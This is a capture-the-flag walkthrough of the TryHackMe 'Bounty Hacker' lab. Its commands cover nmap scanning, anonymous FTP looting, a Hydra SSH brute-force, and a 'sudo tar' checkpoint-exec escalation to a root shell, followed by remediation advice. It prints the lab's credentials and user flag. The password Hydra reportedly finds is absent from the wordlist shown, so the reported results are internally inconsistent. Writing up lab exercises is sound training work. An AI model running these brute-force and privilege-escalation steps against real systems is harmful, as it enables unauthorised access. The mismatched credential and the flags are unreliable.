# TryHackMe: Bounty Hacker — Walkthrough

**Target:** 10.130.145.201
**Category:** Boot2Root / CTF
**Objective:** Enumerate services, gain a foothold via credential exposure, and escalate to root.

---

## 1. Reconnaissance & Enumeration

Set the target IP and run an aggressive Nmap scan (`-sV` service detection, `-sC` default scripts, `-Pn` skip host discovery, `-T4` timing, `--min-rate` to speed up):

```bash
export IP=10.130.145.201
sudo nmap -sV -sC -Pn -T4 -v --min-rate 10000 $IP
```

**Results — 3 open ports:**

| Port | Service | Version |
|------|---------|---------|
| 21   | FTP     | vsftpd 3.0.5 |
| 22   | SSH     | OpenSSH |
| 80   | HTTP    | — |

![Nmap scan results](media/nmap-scan.png)

The web root on port 80 gave thematic/lore context for the room (references matching the *Cowboy Bebop* universe), which becomes relevant later when guessing usernames.

---

## 2. Exploitation & Credential Harvesting

### 2.1 Anonymous FTP login

vsftpd 3.0.5 allowed anonymous authentication:

```bash
ftp $IP
# Name: anonymous
# Password: (blank)
ftp> ls
-rw-rw-r--   1 ftp   ftp    418 Jun 07  2020 locks.txt
-rw-rw-r--   1 ftp   ftp     68 Jun 07  2020 task.txt
ftp> mget *
ftp> bye
```

![Anonymous FTP login and file download](media/ftp-anon-login.png)

### 2.2 Reviewing the loot

```bash
cat task.txt
```
```
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.
```

```bash
cat locks.txt
```
```
rEddrAGON
ReDdr4g0nSynd!cat3
Dr@gOn$yn9icat3
```

`locks.txt` is a small password wordlist. `task.txt` is a narrative clue — combined with the web page's theming, this points to *Cowboy Bebop* character names as candidate usernames. A `users.txt` was built accordingly:

```bash
cat users.txt
```
```
lin
jet
ed
spike
faye
```

![Extracted usernames](media/users-list.png)

### 2.3 SSH brute-force with Hydra

```bash
hydra ssh://$IP -L ./users.txt -P locks.txt
```

**Result:**
```
[22][ssh] host: 10.130.145.201   login: lin   password: RedDr4gonSynd1cat3
1 of 1 target successfully completed, 1 valid password found
```

![Hydra SSH brute-force result](media/hydra-bruteforce.png)

---

## 3. Initial Access

```bash
ssh lin@$IP
# password: RedDr4gonSynd1cat3
```

Successful login as `lin` on Ubuntu 20.04.6 LTS.

### User flag

```bash
ls
cat user.txt
```
```
THM{CR1M3_SyNd1C4T3}
```

---

## 4. Privilege Escalation

Check sudo rights for the current user:

```bash
sudo -l
```
```
User lin may run the following commands on ip-10-130-145-201:
    (root) /bin/tar
```

![User flag and sudo permissions](media/user-flag-sudo.png)

`lin` can run `/bin/tar` as root with no password required — a well-known GTFOBins privilege escalation vector. `tar` supports a checkpoint hook that executes an arbitrary command mid-archive, which runs with the privileges `tar` was invoked with:

```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

![Sudo tar checkpoint-exec attempt](media/tar-privesc.png)

This spawns an interactive shell running as **root**. From there:

```bash
whoami        # root
cat /root/root.txt
```

> **Note:** the source report's screenshot for this final step is cropped before the root shell confirmation and `root.txt` contents are shown on-screen — it captures the command being issued but not the resulting flag. Re-run the command above against the live target to capture the root flag value directly.

---

## 5. Summary

| Stage | Technique | Result |
|---|---|---|
| Recon | Nmap `-sV -sC` | Found FTP, SSH, HTTP |
| Foothold | Anonymous FTP | Leaked `locks.txt` (passwords) + `task.txt` (clue) |
| Credential attack | Hydra SSH brute-force | `lin:RedDr4gonSynd1cat3` |
| Access | SSH | User flag `THM{CR1M3_SyNd1C4T3}` |
| PrivEsc | `sudo tar` GTFOBins checkpoint-exec | Root shell |

**Root cause / remediation:**
- Disable anonymous FTP access (`anonymous_enable=NO` in `vsftpd.conf`).
- Don't store credentials/hints in world-readable FTP shares.
- Remove `/bin/tar` (or any archive/interpreter binary) from passwordless sudo rules — GTFOBins lists dozens of binaries exploitable this way for privesc.
